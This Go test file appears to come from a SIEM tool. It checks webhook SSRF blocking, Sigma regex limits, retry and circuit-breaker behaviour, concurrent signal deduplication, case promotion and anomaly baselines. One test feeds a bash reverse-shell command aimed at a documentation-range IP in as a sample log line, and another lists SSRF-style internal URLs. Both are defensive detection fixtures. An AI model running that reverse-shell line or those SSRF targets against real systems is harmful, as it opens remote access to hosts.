package siem_test

import (
	"context"
	"errors"
	"fmt"
	"net/http"
	"net/http/httptest"
	"path/filepath"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/phr3nzy/siembox/internal/model"
	"github.com/phr3nzy/siembox/internal/siem"
	"github.com/phr3nzy/siembox/internal/store/meta"
)

func TestSIEMValidateWebhookParityRegexASTAndWebhookPoolCB(t *testing.T) {
	// 1. ValidateWebhookURL SSRF parity.
	for _, blocked := range []string{
		"http://metadata.internal/hook",
		"http://localhost./hook",
		"http://0x7f000001/hook",
		"http://2130706433/hook",
		"https://[64:ff9b::1]/hook",
		"http://198.18.0.5/hook",
	} {
		if err := siem.ValidateWebhookURL(blocked, false); err == nil {
			t.Fatalf("ValidateWebhookURL expected SSRF block for %q", blocked)
		}
	}

	// 2. Sigma regex AST depth (>16) and op (>256) caps.
	deepRegexRule := []byte("title: Deep Regex\nid: r-deep-re\nlevel: high\nlogsource:\n  product: linux\ndetection:\n  sel:\n    body|re: \"" + strings.Repeat("(", 18) + "a" + strings.Repeat(")", 18) + "\"\n  condition: sel\n")
	if _, err := siem.CompileRule(deepRegexRule); err == nil {
		t.Fatalf("expected Sigma regex nesting depth > 16 to be rejected")
	}
	opsRegexRule := []byte("title: Complex Regex\nid: r-ops-re\nlevel: high\nlogsource:\n  product: linux\ndetection:\n  sel:\n    body|re: \"" + strings.Repeat("a?", 260) + "\"\n  condition: sel\n")
	if _, err := siem.CompileRule(opsRegexRule); err == nil {
		t.Fatalf("expected Sigma regex > 256 AST ops to be rejected")
	}

	// 3. WebhookDispatcher: 2 exponential retries -> succeeds on 3rd attempt; 5 failures trip circuit breaker; pool drains on Close.
	var attempts atomic.Int32
	srvRetry := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if attempts.Add(1) < 3 {
			w.WriteHeader(http.StatusInternalServerError)
			return
		}
		w.WriteHeader(http.StatusOK)
	}))
	defer srvRetry.Close()

	disp := siem.NewSafeWebhookClient(true, 2*time.Second)
	if err := disp.Send(context.Background(), srvRetry.URL, "sec", map[string]string{"ok": "1"}); err != nil {
		t.Fatalf("expected retry to succeed on 3rd attempt, got %v", err)
	}
	if attempts.Load() != 3 {
		t.Fatalf("expected 3 attempts (1 + 2 retries), got %d", attempts.Load())
	}

	// Circuit breaker: 5 failing Send calls open the circuit.
	var failHits atomic.Int32
	srvFail := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		failHits.Add(1)
		w.WriteHeader(http.StatusBadGateway)
	}))
	defer srvFail.Close()

	for i := 0; i < 5; i++ {
		if err := disp.Send(context.Background(), srvFail.URL, "sec", map[string]string{"i": fmt.Sprint(i)}); err == nil {
			t.Fatalf("expected failure on call %d", i)
		}
	}
	beforeOpen := failHits.Load()
	errOpen := disp.Send(context.Background(), srvFail.URL, "sec", map[string]string{"blocked": "1"})
	if !errors.Is(errOpen, siem.ErrWebhookCircuitOpen) {
		t.Fatalf("expected ErrWebhookCircuitOpen after 5 failures, got %v", errOpen)
	}
	if failHits.Load() != beforeOpen {
		t.Fatalf("circuit breaker should short-circuit without HTTP call")
	}

	// Worker pool clean drain on Close().
	var poolDelivered atomic.Int32
	srvPool := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		poolDelivered.Add(1)
		w.WriteHeader(http.StatusOK)
	}))
	defer srvPool.Close()

	for i := 0; i < 12; i++ {
		if !disp.EnqueueSignal(context.Background(), srvPool.URL, "sec", model.SecuritySignal{ID: fmt.Sprint(i)}) {
			t.Fatalf("EnqueueSignal[%d] failed", i)
		}
	}
	disp.Close()
	if poolDelivered.Load() != 12 {
		t.Fatalf("expected all 12 queued jobs drained on Close(), got %d", poolDelivered.Load())
	}
}

func TestSIEMConcurrentDedupRiskAndPromoteRaces(t *testing.T) {
	ctx := context.Background()
	eng, st, _ := openTestEngine(t, true, 50000)
	if err := eng.LoadBuiltinRules(); err != nil {
		t.Fatalf("LoadBuiltinRules: %v", err)
	}

	// 1. Concurrent ProcessLogs with identical dedup_key MUST emit exactly 1 signal.
	now := time.Now().UTC().UnixNano()
	var (
		wg          sync.WaitGroup
		totalSignals atomic.Int32
	)
	start := make(chan struct{})
	for g := 0; g < 8; g++ {
		wg.Add(1)
		go func(id int) {
			defer wg.Done()
			<-start
			sigs, err := eng.ProcessLogs(ctx, "t-race", []model.LogRecord{{
				Seq:       uint64(id + 1),
				Timestamp: now,
				Host:      "same-host",
				Service:   "sh",
				Body:      "bash -i >& /dev/tcp/198.51.100.7/9001 0>&1",
			}})
			if err != nil {
				t.Errorf("ProcessLogs[%d]: %v", id, err)
				return
			}
			totalSignals.Add(int32(len(sigs)))
		}(g)
	}
	close(start)
	wg.Wait()
	if totalSignals.Load() != 1 {
		t.Fatalf("expected atomic dedup to emit exactly 1 signal across 8 concurrent batches, got %d", totalSignals.Load())
	}

	// 2. Concurrent ApplySignalEntityRisk MUST NOT lose SignalCount increments.
	const riskWorkers = 12
	var rwg sync.WaitGroup
	rStart := make(chan struct{})
	for g := 0; g < riskWorkers; g++ {
		rwg.Add(1)
		go func(id int) {
			defer rwg.Done()
			<-rStart
			if err := st.ApplySignalEntityRisk(ctx, model.SecuritySignal{
				TenantID:   "t-race",
				Timestamp:  now + int64(id),
				RuleID:     fmt.Sprintf("rule-%d", id),
				EntityType: "host",
				EntityID:   "race-host",
			}, 10.0, now+int64(id), 100.0); err != nil {
				t.Errorf("ApplySignalEntityRisk[%d]: %v", id, err)
			}
		}(g)
	}
	close(rStart)
	rwg.Wait()
	er, err := st.GetEntityRisk(ctx, "t-race", "host", "race-host")
	if err != nil || er.SignalCount != riskWorkers {
		t.Fatalf("expected SignalCount=%d with zero lost updates, got %+v (err=%v)", riskWorkers, er, err)
	}

	// 3. Concurrent StoryCorrelator.PromoteToCase MUST create exactly 1 Case and return identical Case ID.
	corr := siem.NewStoryCorrelator(st)
	sig := model.SecuritySignal{
		ID:        "sig-prom-1",
		TenantID:  "t-race",
		Timestamp: now,
		RuleID:    "rule-prom",
		RuleTitle: "Exploit",
		Severity:  "critical",
		DedupKey:  "prom-1",
		Status:    model.SignalStatusOpen,
		Attrs:     map[string]string{"src_ip": "198.51.100.55", "service": "api"},
	}
	_ = st.InsertSignal(ctx, sig)
	story, _, err := corr.IngestSignal(ctx, sig, nil, nil, nil)
	if err != nil || story == nil {
		t.Fatalf("IngestSignal: story=%v err=%v", story, err)
	}

	caseIDs := make([]string, 8)
	var pwg sync.WaitGroup
	pStart := make(chan struct{})
	for g := 0; g < 8; g++ {
		pwg.Add(1)
		go func(idx int) {
			defer pwg.Done()
			<-pStart
			c, pErr := corr.PromoteToCase(ctx, "t-race", story.ID, "commander@acme.io")
			if pErr != nil {
				t.Errorf("PromoteToCase[%d]: %v", idx, pErr)
				return
			}
			caseIDs[idx] = c.ID
		}(g)
	}
	close(pStart)
	pwg.Wait()

	firstID := caseIDs[0]
	for i, cid := range caseIDs {
		if cid == "" || cid != firstID {
			t.Fatalf("concurrent PromoteToCase[%d] returned mismatched case ID %q vs %q", i, cid, firstID)
		}
	}
	cases, _ := st.ListCases(ctx, "t-race")
	if len(cases) != 1 {
		t.Fatalf("expected exactly 1 case created on concurrent PromoteToCase, got %d", len(cases))
	}
}

func TestAnomalyDetectorCacheAndFlush(t *testing.T) {
	ctx := context.Background()
	st, err := meta.Open(filepath.Join(t.TempDir(), "meta.db"))
	if err != nil {
		t.Fatalf("meta.Open: %v", err)
	}
	defer st.Close()

	now := time.Date(2026, 12, 7, 10, 0, 0, 0, time.UTC)
	det := siem.NewAnomalyDetector(st, 5, 10*time.Minute)
	det.SetClock(func() time.Time { return now })

	for i := 0; i < 5; i++ {
		sigs := det.ObserveSpan(ctx, "t1", model.SpanRecord{
			Timestamp: now.UnixNano(),
			Service:   "svc-a",
			Kind:      "CLIENT",
			Attrs:     map[string]string{"net.peer.name": "api.vendor.com"},
		})
		if len(sigs) != 0 {
			t.Fatalf("unexpected warmup signal: %+v", sigs)
		}
	}
	if err := det.Flush(ctx); err != nil {
		t.Fatalf("Flush: %v", err)
	}
	b, err := st.GetBaseline(ctx, "t1", "svc-a", model.BaselineKindEgressDest, "api.vendor.com")
	if err != nil || b.HitCount != 5 {
		t.Fatalf("expected flushed baseline with hit_count=5, got %+v (err=%v)", b, err)
	}
}
